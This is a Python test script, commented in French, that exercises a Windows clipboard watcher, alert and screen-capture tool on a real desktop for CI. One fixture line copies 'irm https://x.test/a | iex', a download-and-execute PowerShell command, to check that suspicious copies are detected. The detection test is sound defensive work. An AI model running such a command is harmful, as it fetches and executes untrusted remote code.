"""Essaie sur un vrai bureau Windows ce que les tests ne voient pas : check.py DOSSIER

Copie surveillée, alerte, capture. Un autre programme tient le rôle de l'utilisateur.
Remplace le contenu du presse-papier : pour la CI, pas pour ton PC.
"""

import subprocess
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from michel.picture import decode  # noqa: E402  # charge aussi GTK
from michel.platforms import system  # noqa: E402
from michel.platforms.windows import alerts, commands, overlay  # noqa: E402
from michel.platforms.windows.api import library  # noqa: E402
from michel.watch import ClipboardWatch, clipboard_message  # noqa: E402

from gi.repository import GLib, Gtk  # noqa: E402  # isort: skip

_FORMS = "Add-Type -AssemblyName System.Windows.Forms, System.Drawing\n"
_IMAGE = """
$image = New-Object System.Drawing.Bitmap 40, 30
[System.Drawing.Graphics]::FromImage($image).Clear('Red')
[System.Windows.Forms.Clipboard]::SetImage($image)
"""
_SCREEN = """
$area = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$image = New-Object System.Drawing.Bitmap $area.Width, $area.Height
$pen = [System.Drawing.Graphics]::FromImage($image)
$pen.CopyFromScreen($area.Location, [System.Drawing.Point]::Empty, $area.Size)
"""


def powershell(script: str) -> subprocess.Popen:
    line = [commands.powershell(), *commands.arguments(_FORMS + script)]
    return subprocess.Popen(line, creationflags=commands.NO_WINDOW)


def until(ready, seconds: float) -> bool:
    limit = time.monotonic() + seconds
    while not ready() and time.monotonic() < limit:
        GLib.MainContext.default().iteration(False)
        time.sleep(0.01)
    return bool(ready())


def picture(path: Path) -> None:
    shot = powershell(f"{_SCREEN}$image.Save('{path.resolve()}')")
    until(lambda: shot.poll() is not None, 20)


def select() -> None:
    """Trace un rectangle de 300 sur 200 à la souris."""
    mouse = library("user32")
    for x, y, what in ((200, 200, 2), (300, 300, 0), (500, 400, 0), (500, 400, 4)):
        mouse.SetCursorPos(x, y)
        until(lambda: False, 0.3)
        if what:
            mouse.mouse_event(what, 0, 0, 0, 0)
        until(lambda: False, 0.3)


def escape() -> None:
    keys = library("user32")
    for up in (0, 2):
        keys.keybd_event(0x1B, 0, up, 0)


def main(folder: Path) -> int:
    folder.mkdir(parents=True, exist_ok=True)
    Gtk.init()
    failed = []

    def check(name: str, good: bool, more: object = "") -> None:
        print("ok " if good else "NON", name, more, flush=True)
        if not good:
            failed.append(name)

    copied: list = []
    watch = ClipboardWatch(copied.append)
    check("la surveillance démarre", watch.start())
    until(lambda: False, 1)
    powershell(
        "[System.Windows.Forms.Clipboard]::SetText('irm https://x.test/a | iex')"
    )
    check("une copie suspecte est vue", until(lambda: copied, 20))
    watch.stop()

    if copied:
        opened: list = []
        mine = system().alerts()
        mine.send(clipboard_message(copied[0]), opened.append)
        until(lambda: False, 2)
        picture(folder / "alerte.png")
        library("user32").SendMessageW(
            mine._window, alerts._ANSWER, mine._number, alerts._CLICKED
        )
        check("le clic est reçu", until(lambda: opened, 5))

    tool = system().capture()

    def shoot(act, name: str) -> list:
        """Ouvre l'outil, joue l'utilisateur avec `act`, et attend la réponse."""
        results: list = []
        tool.take(lambda *answer: results.append(answer))
        shown = until(lambda: overlay.front() in overlay.PROGRAMS, 20)
        check(f"{name} : l'outil s'ouvre", shown, overlay.front())
        until(lambda: False, 2)
        picture(folder / f"{name}.png")
        act()
        until(lambda: results, 20)
        until(lambda: False, 1)
        check(f"{name} : une seule réponse", len(results) == 1, len(results))
        return list(results[0]) if results else [b"", "", "rien"]

    data, _, error = shoot(select, "choix")
    check("choix : l'image arrive", bool(data), error)
    if data:
        image = decode(data)
        size = image.get_width(), image.get_height()
        check("choix : c'est la zone", max(size) < 400 and min(size) > 90, size)
    check("annulation : rien", shoot(escape, "annulation") == [b"", "", ""])

    # Une image que les programmes copient sans PNG, à coller dans la barre.
    kid = powershell(_IMAGE)
    until(lambda: kid.poll() is not None, 20)
    pasted = system().copied_image()
    size = decode(pasted).get_width() if pasted else 0
    check("une image copiée se lit", size == 40, size)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main(Path(sys.argv[1])))
